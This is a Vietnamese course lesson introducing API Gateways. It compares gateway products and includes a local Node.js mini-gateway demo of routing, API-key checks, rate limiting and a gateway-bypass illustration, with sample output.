<p>Tạm quên những sơ đồ kiến trúc rối rắm. Hãy tưởng tượng một toà nhà văn phòng cao tầng có mười công ty khác nhau thuê chỗ. Bạn đến nộp hồ sơ cho công ty Kế toán ở tầng 7. Bạn không thể leo thang thoát hiểm thẳng lên tầng 7, và công ty Kế toán cũng không thuê riêng một chú bảo vệ đứng ngoài vỉa hè. Thay vào đó, <strong>mọi vị khách đều đi qua đúng một quầy lễ tân ở sảnh tầng trệt</strong>:</p>
<div class="kv-grid">
  <div class="kv"><span class="k">🏢 Quầy lễ tân ở sảnh = API Gateway (cổng API)</span><span class="v">Một địa chỉ duy nhất cho cả toà nhà. Khách chỉ nói chuyện với quầy; công ty bên trong có đổi tầng hay đổi số phòng thì khách không cần biết.</span></div>
  <div class="kv"><span class="k">🗺️ Bảng chỉ tầng = Route (tuyến đường)</span><span class="v">Luật đối chiếu yêu cầu đến (tên miền, đường dẫn, phương thức HTTP) để chỉ tới đúng service bên trong.</span></div>
  <div class="kv"><span class="k">🚪 Từng công ty = Upstream Service (dịch vụ phía sau)</span><span class="v">Một ứng dụng backend độc lập (ví dụ service Node.js hoặc Spring Boot) chỉ tập trung xử lý nghiệp vụ của riêng nó.</span></div>
  <div class="kv"><span class="k">🪪 Kiểm thẻ ra vào = Authentication (xác thực: API key / JWT / OAuth2)</span><span class="v">Kiểm đúng một lần ở cửa. Người không có thẻ hợp lệ bị mời về ngay tại sảnh, chưa kịp bấm thang máy.</span></div>
  <div class="kv"><span class="k">🔄 Cửa xoay chỉ cho N người/phút = Rate limiting (giới hạn lượt gọi)</span><span class="v">Chặn một khách hoặc một đối tác gọi dồn dập làm nghẹt thang máy và đánh sập cả toà nhà.</span></div>
  <div class="kv"><span class="k">📌 Tờ thông báo dán sẵn ở quầy = Response cache (bộ nhớ đệm phản hồi)</span><span class="v">Những câu hỏi công khai ai cũng hỏi giống nhau được lễ tân trả lời ngay trong vài mili-giây mà không làm phiền tầng 7.</span></div>
  <div class="kv"><span class="k">📒 Sổ ghi khách = Access log &amp; metrics (log truy cập và chỉ số đo)</span><span class="v">Mọi lượt ra vào đều được đóng dấu mã yêu cầu, người gọi, đích đến, kết quả và thời gian xử lý theo cùng một chuẩn.</span></div>
  <div class="kv"><span class="k">👥 Đổi lễ tân ca mới từ từ = Canary release (phát hành thử từng phần)</span><span class="v">Chuyển thử 5% khách sang đội mới ở tầng 8; nếu có trục trặc, quay 100% về đội cũ ngay tại quầy trong vài giây.</span></div>
</div>
<p>Hai tai nạn kinh điển của tầng cổng vào cũng khớp y hệt hình ảnh này: nếu <strong>quầy lễ tân nghỉ làm mà không có người trực thay</strong>, cả mười công ty bên trong đang khoẻ mạnh cũng chẳng ai vào gặp được — đó là <strong>Single Point of Failure</strong> (điểm chết duy nhất). Còn nếu <strong>cửa sau đi vào toà nhà quên khoá</strong>, kẻ xấu đi thẳng lên tầng 7 mà bỏ qua toàn bộ khâu kiểm thẻ, cửa xoay đếm lượt và sổ ghi khách — đó là <strong>Gateway Bypass</strong> (đi vòng bỏ qua cổng).</p>
<p>Giờ đọc lại định nghĩa chuẩn, bạn sẽ thấy mọi chữ đều rõ nghĩa: <strong>API Gateway</strong> là một máy chủ đứng ở cửa vào của hệ thống backend, cung cấp một địa chỉ thống nhất cho mọi client, thực hiện các chính sách dùng chung ở tầng API đúng một lần (chia đường, kiểm vé, giới hạn lượt gọi, cache, CORS, ghi log, chia lưu lượng phát hành) rồi chuyển request sạch tới đúng service phía sau. Nói nôm na, <strong>CORS</strong> (<em>Cross-Origin Resource Sharing</em> — chia sẻ tài nguyên khác nguồn) là cơ chế trình duyệt chỉ cho trang ở địa chỉ này đọc phản hồi từ địa chỉ khác khi máy chủ cho phép rõ ràng bằng header phản hồi (xem kỹ ở <a href="/courses/api-design/learn?lessonSlug=api-6-4-cors">API Design 6.4</a>).</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Client gọi một địa chỉ</span><span class="lz-d">Web, app điện thoại hoặc đối tác chỉ gọi <code>GET /api/bookings/list</code> tới một tên miền gateway, không nhớ cổng nội bộ.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Khớp route (chia đường)</span><span class="lz-d">Gateway soi đường dẫn, tên miền, method, cắt bỏ tiền tố nếu cấu hình và chọn đúng service đích.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Kiểm vé xác thực</span><span class="lz-d">Kiểm API key, chữ ký JWT hoặc token OAuth2 đúng một lần; sai hoặc thiếu thì trả <code>401</code> ngay tại cửa.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Cửa xoay &amp; cache</span><span class="lz-d">Kiểm hạn mức theo từng người gọi (vượt thì trả <code>429</code>); dữ liệu công khai có sẵn trong cache thì trả luôn.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 5</span><span class="lz-t">Chuyển tới service</span><span class="lz-d">Đẩy request kèm danh tính đã xác minh và mã lần vết (correlation ID) xuống service Node.js hoặc Spring Boot.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 6</span><span class="lz-t">Ghi sổ &amp; đo lưu lượng</span><span class="lz-d">Ghi mã trạng thái, độ trễ upstream và tên consumer vào log tập trung và chỉ số Prometheus.</span></div>
</div>

<p><strong>Nếu KHÔNG có gateway trong đồ án nhóm nhiều service thì sao?</strong> Hình dung nhóm làm đồ án nhóm tách backend thành ba service: service phòng lab bằng Node.js, service đặt lịch bằng Spring Boot và một worker gửi thông báo. Không có gateway, frontend React và app di động phải gắn cứng ba địa chỉ cổng khác nhau; cả Node.js lẫn Spring Boot đều phải tự viết lại đoạn kiểm JWT, đếm lượt gọi và bật CORS (sửa một quy định phải sửa ba kho mã bằng hai ngôn ngữ khác nhau); hễ một bạn đổi cổng chạy là app vỡ hàng loạt. Gom phần việc chung đó ra cửa giải quyết triệt để mớ bòng bong này.</p>
<div class="callout warn"><p><strong>Điều quan trọng không kém — khi nào hệ thống KHÔNG cần API Gateway:</strong> nếu toàn bộ backend của bạn chỉ là một ứng dụng nguyên khối (monolith — một tiến trình Express hoặc Spring Boot duy nhất) phục vụ một frontend, việc nhét thêm Kong ra trước chỉ tăng thêm một chặng mạng, thêm một container phải chăm sóc và thêm một chỗ dễ cấu hình sai — trong khi Nginx thuần (hoặc middleware ngay trong Express/Spring) đã dư sức lo hết. <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-9-bat-dau-khi-nao-can">Bài Bắt đầu tại đây (2/2)</a> sẽ đưa bảng kiểm chi tiết giúp bạn tự quyết định khi nào nên dùng và khi nào nên né.</p></div>

<h3>API Gateway ra đời thế nào — và ai đang dùng ngoài đời thật</h3>
<p>Thời ứng dụng web chỉ là một khối monolith duy nhất, một máy chủ reverse proxy thuần đứng trước ứng dụng là đủ. Bước ngoặt diễn ra trong thập niên 2010, khi các hệ thống lớn tách thành hàng chục tới hàng trăm microservice và cùng lúc phải phục vụ trình duyệt máy tính, app iOS, Android, TV thông minh lẫn đối tác gọi API — mỗi nhóm client cần hạn mức và cách định tuyến riêng:</p>
<ul>
  <li><strong>Cổng biên ở quy mô streaming (Netflix Zuul):</strong> Netflix phổ biến mô hình cổng biên (Edge Service) bằng cách đặt <strong>Zuul</strong> trước hàng loạt microservice nội bộ để chia đường động, theo dõi lưu lượng, chịu lỗi và bảo vệ hệ thống trước hàng trăm chủng loại thiết bị — mô hình này sau đó được hệ thống hoá rộng rãi trên <em>microservices.io</em> và trong sách <em>Building Microservices</em> của Sam Newman.</li>
  <li><strong>Chuẩn hoá mã chặn quá tải (04/2012 — RFC 6585):</strong> Tổ chức IETF công bố tiêu chuẩn <strong>RFC 6585</strong>, chính thức định nghĩa mã HTTP <code>429 Too Many Requests</code> (quá nhiều yêu cầu). Cùng với header chuẩn <code>Retry-After</code> (thử lại sau bao lâu), đây trở thành ngôn ngữ chung để mọi API Gateway từ chối client gọi quá hạn mức một cách lịch sự.</li>
  <li><strong>Thời đại gateway đám mây và hệ sinh thái plugin:</strong> <strong>AWS API Gateway</strong> giúp các đội chạy trên đám mây có sẵn cổng được quản lý, tính tiền theo lượt gọi; <strong>Google Cloud Apigee</strong> đi theo hướng quản trị API trọn vòng đời cho doanh nghiệp lớn (cổng lập trình viên, đo đạc và bán gói API); <strong>Kong</strong> dựng cả hệ sinh thái plugin trên nền OpenResty/Nginx (khoá này dùng ảnh Docker mã nguồn mở chính thức <code>kong:3.9</code>, giấy phép Apache-2.0); còn các đội Java có <strong>Spring Cloud Gateway</strong> ngay trong hệ sinh thái Spring.</li>
  <li><strong>Bản đồ rủi ro riêng cho tầng API (2023 — OWASP API Security Top 10):</strong> OWASP công bố bản cập nhật 2023 cho 10 lỗ hổng API nghiêm trọng nhất, nhấn mạnh lỗi xác thực, tiêu thụ tài nguyên không giới hạn (thiếu rate limit) và quản lý điểm cuối lỏng lẻo — đúng những điểm mà API Gateway giúp kiểm soát ngay tại cửa vào.</li>
</ul>

<p>Chương 7 (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-7-4-bang-chon">Bài 7.4</a>) sẽ so từng tiêu chí chi tiết để bạn tự tin bảo vệ lựa chọn trước hội đồng, nhưng ngay hôm nay bạn nên nắm nhanh năm gương mặt quen thuộc nhất:</p>
<table>
  <thead>
    <tr><th>Công cụ</th><th>Điểm mạnh cốt lõi</th><th>Điểm cần cân nhắc</th><th>Hợp với ai</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Kong Gateway OSS (<code>kong:3.9</code>)</strong></td><td>Chạy trên nền OpenResty/Nginx; nhiều plugin sẵn (xác thực, rate limit, cache, Prometheus) và chế độ DB-less khai báo bằng YAML.</td><td>Tự vận hành; một số plugin nâng cao như <code>openid-connect</code>, <code>canary</code>, <code>mtls-auth</code>, <code>rate-limiting-advanced</code> thuộc bản trả phí.</td><td>Hệ nhiều service chạy trên VPS, Docker hoặc Kubernetes cần kiểm soát toàn phần, không khoá chặt nhà cung cấp.</td></tr>
    <tr><td><strong>Nginx thuần</strong></td><td>Rất nhẹ, cực nhanh, ít tầng trung gian và nhiều người đã quen cấu hình sẵn.</td><td>Không có sẵn sổ quản lý consumer/API key hay kho plugin API — muốn làm phức tạp phải viết thêm Lua hoặc code riêng.</td><td>Một backend monolith, web tĩnh + một API, reverse proxy và cân bằng tải gọn nhẹ.</td></tr>
    <tr><td><strong>AWS API Gateway</strong></td><td>Quản lý trọn gói, tự co giãn theo tải, ghép mượt với AWS Lambda và IAM.</td><td>Tính tiền theo số lượng request; gắn chặt với hệ sinh thái AWS; có giới hạn kích thước và timeout riêng.</td><td>Đội dùng serverless hoặc chạy thuần AWS, không muốn tự nuôi máy chủ gateway.</td></tr>
    <tr><td><strong>Google Cloud Apigee</strong></td><td>Quản trị API cấp doanh nghiệp: báo cáo sâu, cổng tài liệu cho đối tác, chia gói tính tiền, phân quyền chặt.</td><td>Chi phí và độ nặng vận hành cao hơn nhiều so với một proxy gọn nhẹ.</td><td>Ngân hàng, viễn thông, tập đoàn lớn bán hoặc chia sẻ API ra bên ngoài.</td></tr>
    <tr><td><strong>Spring Cloud Gateway</strong></td><td>Viết bằng Java/Spring (có hai starter WebFlux và WebMvc theo tài liệu bản 5.1.1); khớp hoàn toàn với đội Java.</td><td>Tự tinh chỉnh JVM và viết bộ lọc bằng mã Java thay vì bật/tắt plugin có sẵn.</td><td>Công ty chuẩn hoá toàn bộ backend trên Spring Boot và thích quản lý filter như mã Java.</td></tr>
  </tbody>
</table>
<p><em>Lưu ý về gateway viết bằng Node.js:</em> một số bài viết cũ vẫn nhắc tới <code>express-gateway</code>, nhưng tệp README trên GitHub chính thức của dự án đã ghi rõ ngừng duy trì — nên khoá này KHÔNG dạy nó như lựa chọn chạy thật trên production (bạn sẽ xem giới hạn của việc tự viết gateway bằng Node.js ở <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-7-3-spring-node">Bài 7.3</a>).</p>

<div class="note-ct"><p><strong>Thực tế đang chạy trên chính cuongthai.com:</strong> cuongthai.com hiện chạy theo chuỗi <code>Cloudflare (DNS + proxy) → nginx → Docker Compose</code> trên một VPS 6 GB RAM (frontend Next.js, backend Express + TypeScript, PostgreSQL qua Prisma, Redis). Vì phần web chính chỉ có một backend Express duy nhất, <strong>dùng Nginx thuần ở cửa là quyết định hoàn toàn hợp lý</strong> — gắn thêm Kong lúc này chỉ thêm tầng vận hành mà chưa có nhiều service để hưởng lợi. Dù vậy, chính cuongthai.com đã nếm đủ trải nghiệm thật của tầng cổng vào: ngày <strong>18/08/2026</strong>, dựng ảnh backend nhầm Dockerfile (nền Alpine/musl trong khi engine Prisma cần glibc) khiến build xanh, đẩy xanh nhưng container backend khởi động lại vô tận, và cổng Nginx phía trước trả <strong>lỗi 502 khoảng bảy phút</strong>; ngoài ra <strong>Cloudflare cắt mọi request chờ quá khoảng 100–125 giây (lỗi 524)</strong> nên tác vụ AI chạy lâu buộc phải chuyển sang stream hoặc chạy nền. Thú vị là riêng phần tính năng AI của cuongthai.com lại đang áp đúng tư duy gateway: mọi lời gọi LLM đi qua một cổng duy nhất phân tuyến theo loại việc và có cầu dao tự chuyển cổng dự phòng khi gặp lỗi xác thực.</p></div>

<h3>API Gateway khác gì reverse proxy, load balancer và service mesh</h3>
<p>Trong buổi phỏng vấn thực tập hay đi làm, bốn cái tên này bị nói lẫn với nhau nhiều nhất vì cả bốn đều đứng trung gian chuyển tiếp lưu lượng HTTP. Đặt cả bốn lên cùng một chồng tầng, bạn sẽ thấy mỗi thứ giữ một vai khác hẳn (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-1-so-sanh">Bài 0.1</a> sẽ mổ xẻ sâu từng ranh giới):</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">1. Reverse Proxy (proxy ngược ở biên)</span><span class="lz-v">Đứng trước máy chủ nội bộ để kết thúc TLS (HTTPS), giấu IP thật, phục vụ tệp tĩnh và chuyển tiếp HTTP (vd: Nginx thuần, Cloudflare). Hiểu giao thức HTTP, không hiểu khái niệm gói khách hàng API.</span></div>
  <div class="lz-layer"><span class="lz-k">2. Load Balancer (bộ cân bằng tải)</span><span class="lz-v">Chia đều lưu lượng vào <strong>nhiều bản sao giống hệt nhau của cùng một service</strong> (round-robin, ít kết nối nhất) và tự bỏ qua máy đang chết.</span></div>
  <div class="lz-layer"><span class="lz-k">3. API Gateway (cổng API — lưu lượng Bắc–Nam)</span><span class="lz-v">Là reverse proxy <strong>cộng thêm phần việc của tầng API</strong>: chia đường sang <strong>nhiều service khác nhau</strong>, kiểm API key/JWT, giới hạn lượt gọi theo từng consumer, cache phản hồi, xử lý CORS và đánh phiên bản API.</span></div>
  <div class="lz-layer"><span class="lz-k">4. Service Mesh (lưới dịch vụ — lưu lượng Đông–Tây bên trong)</span><span class="lz-v">Quản lý lưu lượng <strong>giữa các service nội bộ nói chuyện với nhau</strong> (mTLS — hai bên cùng trình chứng chỉ — giữa các pod, thử lại, thu thập vết qua proxy sidecar như Istio, Linkerd) — không sinh ra để thay cửa vào công cộng.</span></div>
</div>

<table>
  <thead>
    <tr><th>Thành phần</th><th>Câu hỏi chính nó trả lời</th><th>Hướng lưu lượng</th><th>Học kỹ ở đâu trên web</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Reverse Proxy</strong></td><td>Làm sao giấu máy chủ nội bộ, gắn HTTPS và chuyển tiếp HTTP an toàn?</td><td>Client → Máy chủ</td><td>Khoá <a href="/courses/nginx">Nginx</a></td></tr>
    <tr><td><strong>Load Balancer</strong></td><td>Bản sao khoẻ mạnh nào của <em>cùng service này</em> nên nhận request tiếp theo?</td><td>Proxy → Các bản sao</td><td><a href="/courses/nginx/learn?lessonSlug=nginx-9-1-khoi-upstream">Nginx 9.1</a> &amp; <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-2-upstream-lb">Bài 1.2</a></td></tr>
    <tr><td><strong>API Gateway</strong></td><td>Ai đang gọi, có hợp lệ không, còn lượt không, và service nào phụ trách đường dẫn này?</td><td>Client bên ngoài → Nhiều service (Bắc–Nam)</td><td><strong>Chính khoá này</strong></td></tr>
    <tr><td><strong>Service Mesh</strong></td><td>Service A gọi Service B bên trong cụm lớn sao cho mã hoá và chịu lỗi?</td><td>Service → Service (Đông–Tây)</td><td>Sẽ học kỹ ở <a href="/courses/software-architecture/learn?lessonSlug=swarch-10-2-gateway-bff">Software Architecture 10.2</a> &amp; <a href="/courses/kubernetes">Kubernetes</a></td></tr>
  </tbody>
</table>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/nginx/learn?lessonSlug=nginx-3-1-proxy-pass">Nginx 3.1 (proxy_pass)</a> và <a href="/courses/nginx/learn?lessonSlug=nginx-9-1-khoi-upstream">Nginx 9.1 (khối upstream và bốn cách chọn máy)</a>: cách reverse proxy viết lại đường dẫn và rải tải sang nhiều bản sao bằng round-robin, weight, least_conn hay ip_hash. Khoá này đứng trên nền đó và không giảng lại cú pháp Nginx thuần, mà đi thẳng vào định tuyến tầng API, quản lý consumer, chuỗi plugin, cấu hình Kong khai báo và vận hành cổng cho nhiều service.</p></div>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/api-design/learn?lessonSlug=api-5-3-rate-limit">API Design 5.3</a>, <a href="/courses/authentication/learn?lessonSlug=auth-8-1-oauth-la-gi">Authentication 8.1</a> và <a href="/courses/redis/learn?lessonSlug=rd-3-5-gioi-han-tan-suat">Redis 3.5</a>: nguyên lý xô token, bản chất OAuth2/OIDC và cách đếm tần suất trong Redis ở tầng ứng dụng. Ở khoá này, chúng ta nhấc toàn bộ lớp kiểm soát đó ra <strong>tầng gateway</strong> để mọi service phía sau được bảo vệ đồng nhất.</p></div>
<p>Ranh giới với các khoá lân cận trên web rất rõ: thiết kế hợp đồng REST học ở <a href="/courses/api-design">API Design</a>; mật mã và JWT/OAuth từ gốc học ở <a href="/courses/authentication">Authentication</a>; đọc log và hệ thống quan sát học ở <a href="/courses/log-tu-a-den-z">Log từ A–Z</a> và <a href="/courses/observability-monitoring">Observability</a>; còn Ingress/Gateway API trên cụm sẽ học kỹ ở <a href="/courses/kubernetes">Kubernetes</a>, chặn tấn công tràn lưu lượng ở biên sẽ học kỹ ở <a href="/courses/ddos-protection">DDoS Protection</a>, và cơ chế retry/circuit breaker phân tán sẽ học kỹ ở <a href="/courses/distributed-systems">Distributed Systems</a>.</p>

<h3>Chạy thử từng bước: tự dựng API Gateway mini bằng Node.js — và bản Kong 3.9 tương đương</h3>
<p>Lý thuyết suông rất dễ quên; nhìn tận mắt một request thật đi vào cổng, bị chặn hoặc được gắn thẻ đi tiếp sẽ nhớ ngay. Ta tách rõ hai lớp: (1) <strong>cơ chế chạy thật</strong> bằng một gateway mini viết thuần Node.js (không cài gói ngoài, chạy trên Node 22+ ở cả macOS, Windows lẫn Linux) có output đo thật; (2) <strong>cấu hình Kong OSS 3.9 tương đương</strong> để bạn tự chạy bằng Docker Compose trên máy mình.</p>
<p>Trong chương trình dưới đây, cổng <code>21401</code> và <code>21402</code> đóng vai hai service độc lập phía sau (mô phỏng service phòng lab viết bằng Node.js và service đặt lịch viết bằng Spring Boot), còn cổng <code>21400</code> là API Gateway duy nhất đứng ở cửa. Lưu tệp thành <code>chay/api-gateway-0-8-bat-dau-tai-day/01-mini-gateway.mjs</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-8-bat-dau-tai-day/01-mini-gateway.mjs</span>
<span class="tok-comment">// Chạy thử bằng Node 22+: node chay/api-gateway-0-8-bat-dau-tai-day/01-mini-gateway.mjs</span>
import http from 'node:http';

const PORT_GW = 21400;
const PORT_LABS = 21401;
const PORT_BOOKINGS = 21402;

const API_KEYS = new Map([
  ['key-student-01', { consumer: 'student-01', limit: 3 }],
]);
const hits = { labs: 0, bookings: 0 };
const counters = new Map(); <span class="tok-comment">// consumer -&gt; { count, resetAt }</span>

<span class="tok-comment">// 1. Hai service phía sau (mô phỏng service Node.js và service Spring Boot)</span>
const labsService = http.createServer((req, res) =&gt; {
  hits.labs++;
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    service: 'labs-node',
    path: req.url,
    consumer: req.headers['x-consumer-id'] ?? 'NONE (bypassed!)',
    requestId: req.headers['x-request-id'] ?? 'NONE',
    rooms: ['Lab-A101', 'Lab-IoT-202'],
  }));
});

const bookingsService = http.createServer((req, res) =&gt; {
  hits.bookings++;
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    service: 'bookings-spring',
    path: req.url,
    consumer: req.headers['x-consumer-id'] ?? 'NONE (bypassed!)',
    requestId: req.headers['x-request-id'] ?? 'NONE',
    bookings: [{ id: 'BK-01', room: 'Lab-A101', slot: '09:00-11:00' }],
  }));
});

<span class="tok-comment">// 2. Bảng chia đường (routes) và cổng vào (Mini API Gateway)</span>
const ROUTES = [
  { prefix: '/api/labs', target: &#96;http://127.0.0.1:&#36;{PORT_LABS}&#96;, name: 'labs-service' },
  { prefix: '/api/bookings', target: &#96;http://127.0.0.1:&#36;{PORT_BOOKINGS}&#96;, name: 'bookings-service' },
];

let reqSeq = 0;
const gateway = http.createServer(async (req, res) =&gt; {
  const start = Date.now();
  const reqId = &#96;gw-&#36;{String(++reqSeq).padStart(3, '0')}&#96;;
  const urlPath = req.url ?? '/';

  <span class="tok-comment">// Bước A: Khớp route và cắt tiền tố (giống strip_path: true của Kong)</span>
  const route = ROUTES.find((r) =&gt; urlPath === r.prefix || urlPath.startsWith(r.prefix + '/'));
  if (!route) {
    res.writeHead(404, { 'Content-Type': 'application/json', 'X-Request-Id': reqId });
    res.end(JSON.stringify({ error: 'Route not found at gateway' }));
    console.log(&#96;[GW-LOG] &#36;{reqId} &#36;{req.method} &#36;{urlPath} -&gt; 404 (no route)&#96;);
    return;
  }

  <span class="tok-comment">// Bước B: Kiểm vé một lần ở cửa (API key)</span>
  const key = req.headers['x-api-key'];
  const auth = typeof key === 'string' ? API_KEYS.get(key) : null;
  if (!auth) {
    res.writeHead(401, { 'Content-Type': 'application/json', 'X-Request-Id': reqId });
    res.end(JSON.stringify({ error: 'Invalid or missing API key' }));
    console.log(&#96;[GW-LOG] &#36;{reqId} &#36;{req.method} &#36;{urlPath} -&gt; 401 (blocked at door)&#96;);
    return;
  }

  <span class="tok-comment">// Bước C: Cửa xoay giới hạn lượt gọi (cửa sổ cố định 60 giây, tối đa 3 lượt)</span>
  const now = Date.now();
  let bucket = counters.get(auth.consumer);
  if (!bucket || now &gt;= bucket.resetAt) {
    bucket = { count: 0, resetAt: now + 60_000 };
    counters.set(auth.consumer, bucket);
  }
  if (bucket.count &gt;= auth.limit) {
    const retryAfter = Math.max(1, Math.ceil((bucket.resetAt - now) / 1000));
    res.writeHead(429, {
      'Content-Type': 'application/json',
      'X-Request-Id': reqId,
      'RateLimit-Limit': String(auth.limit),
      'RateLimit-Remaining': '0',
      'Retry-After': String(retryAfter),
    });
    res.end(JSON.stringify({ error: 'Rate limit exceeded', retryAfterSec: retryAfter }));
    console.log(&#96;[GW-LOG] &#36;{reqId} consumer=&#36;{auth.consumer} &#36;{urlPath} -&gt; 429 (limit=&#36;{auth.limit})&#96;);
    return;
  }
  bucket.count++;
  const remaining = auth.limit - bucket.count;

  <span class="tok-comment">// Bước D: Chuyển tiếp tới đúng service kèm danh tính đã xác minh</span>
  const downstreamPath = urlPath.slice(route.prefix.length) || '/';
  const upstream = await fetch(route.target + downstreamPath, {
    headers: { 'x-consumer-id': auth.consumer, 'x-request-id': reqId },
  });
  const body = await upstream.text();
  const elapsed = Date.now() - start;

  res.writeHead(upstream.status, {
    'Content-Type': 'application/json',
    'X-Request-Id': reqId,
    'X-Routed-Service': route.name,
    'RateLimit-Limit': String(auth.limit),
    'RateLimit-Remaining': String(remaining),
  });
  res.end(body);
  console.log(&#96;[GW-LOG] &#36;{reqId} consumer=&#36;{auth.consumer} &#36;{urlPath} -&gt; &#36;{route.name}&#36;{downstreamPath} &#36;{upstream.status} (&#36;{elapsed}ms, rem=&#36;{remaining})&#96;);
});

const listen = (srv, port) =&gt; new Promise((ok) =&gt; srv.listen(port, '127.0.0.1', ok));
const close = (srv) =&gt; new Promise((ok) =&gt; srv.close(ok));
const guard = setTimeout(() =&gt; { console.error('Timeout guard triggered'); process.exit(1); }, 15_000);
guard.unref();

async function call(label, url, headers = {}) {
  const r = await fetch(url, { headers });
  const text = await r.text();
  const rem = r.headers.get('ratelimit-remaining');
  const retry = r.headers.get('retry-after');
  const svc = r.headers.get('x-routed-service');
  const meta = [
    svc ? &#96;service=&#36;{svc}&#96; : null,
    rem !== null ? &#96;rem=&#36;{rem}&#96; : null,
    retry ? &#96;Retry-After=&#36;{retry}s&#96; : null,
  ].filter(Boolean).join(', ');
  console.log(&#96;&#36;{label} =&gt; HTTP &#36;{r.status}&#36;{meta ? &#96; [&#36;{meta}]&#96; : ''}&#96;);
  console.log(&#96;  body: &#36;{text}&#96;);
}

try {
  await Promise.all([
    listen(labsService, PORT_LABS),
    listen(bookingsService, PORT_BOOKINGS),
    listen(gateway, PORT_GW),
  ]);

  console.log('=== 1. Goi qua Gateway khong co API key ===');
  await call('REQ 1', &#96;http://127.0.0.1:&#36;{PORT_GW}/api/labs/rooms&#96;);

  console.log('&#92;n=== 2. Goi qua Gateway co API key (chia duong toi 2 service) ===');
  await call('REQ 2', &#96;http://127.0.0.1:&#36;{PORT_GW}/api/labs/rooms&#96;, { 'x-api-key': 'key-student-01' });
  await call('REQ 3', &#96;http://127.0.0.1:&#36;{PORT_GW}/api/bookings/list&#96;, { 'x-api-key': 'key-student-01' });
  await call('REQ 4', &#96;http://127.0.0.1:&#36;{PORT_GW}/api/labs/rooms&#96;, { 'x-api-key': 'key-student-01' });

  console.log('&#92;n=== 3. Vuot han muc (luot thu 4 trong cua so 60s) ===');
  await call('REQ 5', &#96;http://127.0.0.1:&#36;{PORT_GW}/api/bookings/list&#96;, { 'x-api-key': 'key-student-01' });

  console.log('&#92;n=== 4. Duong khong ton tai o Gateway ===');
  await call('REQ 6', &#96;http://127.0.0.1:&#36;{PORT_GW}/api/payments/charge&#96;, { 'x-api-key': 'key-student-01' });

  console.log('&#92;n=== 5. Goc ke xau: di vong cua sau, goi thang service bo qua Gateway ===');
  await call('BYPASS', &#96;http://127.0.0.1:&#36;{PORT_BOOKINGS}/list&#96;);

  console.log(&#96;&#92;n=== Tong so lan cham toi service phia sau ===&#96;);
  console.log(&#96;labs-node hits=&#36;{hits.labs}, bookings-spring hits=&#36;{hits.bookings}&#96;);
} finally {
  clearTimeout(guard);
  await Promise.all([close(gateway), close(labsService), close(bookingsService)]);
}</code></pre>

<p>Chạy ngay trong terminal:</p>
<pre><code class="language-bash">node chay/api-gateway-0-8-bat-dau-tai-day/01-mini-gateway.mjs</code></pre>
<div class="out">=== 1. Goi qua Gateway khong co API key ===
[GW-LOG] gw-001 GET /api/labs/rooms -&gt; 401 (blocked at door)
REQ 1 =&gt; HTTP 401
  body: {"error":"Invalid or missing API key"}

=== 2. Goi qua Gateway co API key (chia duong toi 2 service) ===
[GW-LOG] gw-002 consumer=student-01 /api/labs/rooms -&gt; labs-service/rooms 200 (2ms, rem=2)
REQ 2 =&gt; HTTP 200 [service=labs-service, rem=2]
  body: {"service":"labs-node","path":"/rooms","consumer":"student-01","requestId":"gw-002","rooms":["Lab-A101","Lab-IoT-202"]}
[GW-LOG] gw-003 consumer=student-01 /api/bookings/list -&gt; bookings-service/list 200 (1ms, rem=1)
REQ 3 =&gt; HTTP 200 [service=bookings-service, rem=1]
  body: {"service":"bookings-spring","path":"/list","consumer":"student-01","requestId":"gw-003","bookings":[{"id":"BK-01","room":"Lab-A101","slot":"09:00-11:00"}]}
[GW-LOG] gw-004 consumer=student-01 /api/labs/rooms -&gt; labs-service/rooms 200 (0ms, rem=0)
REQ 4 =&gt; HTTP 200 [service=labs-service, rem=0]
  body: {"service":"labs-node","path":"/rooms","consumer":"student-01","requestId":"gw-004","rooms":["Lab-A101","Lab-IoT-202"]}

=== 3. Vuot han muc (luot thu 4 trong cua so 60s) ===
[GW-LOG] gw-005 consumer=student-01 /api/bookings/list -&gt; 429 (limit=3)
REQ 5 =&gt; HTTP 429 [rem=0, Retry-After=60s]
  body: {"error":"Rate limit exceeded","retryAfterSec":60}

=== 4. Duong khong ton tai o Gateway ===
[GW-LOG] gw-006 GET /api/payments/charge -&gt; 404 (no route)
REQ 6 =&gt; HTTP 404
  body: {"error":"Route not found at gateway"}

=== 5. Goc ke xau: di vong cua sau, goi thang service bo qua Gateway ===
BYPASS =&gt; HTTP 200
  body: {"service":"bookings-spring","path":"/list","consumer":"NONE (bypassed!)","requestId":"NONE","bookings":[{"id":"BK-01","room":"Lab-A101","slot":"09:00-11:00"}]}

=== Tong so lan cham toi service phia sau ===
labs-node hits=2, bookings-spring hits=2</div>
<p><em>(Một lần chạy thật đo trên máy soạn: macOS arm64, Node v22.23.3 — số mili-giây trên máy bạn sẽ khác.)</em> Hãy nhìn kỹ dòng cuối: sáu lượt gọi đi vào gateway, nhưng <code>labs-node</code> chỉ bị chạm đúng 2 lần còn <code>bookings-spring</code> chỉ bị chạm 1 lần qua cổng (cộng 1 lần bị đi vòng)! Cả <code>REQ 1</code> thiếu khoá (401) lẫn <code>REQ 5</code> vượt hạn mức (429) đều bị chặn đứng ngay tại quầy lễ tân, không tốn một nhịp CPU hay kết nối CSDL nào của service phía sau.</p>

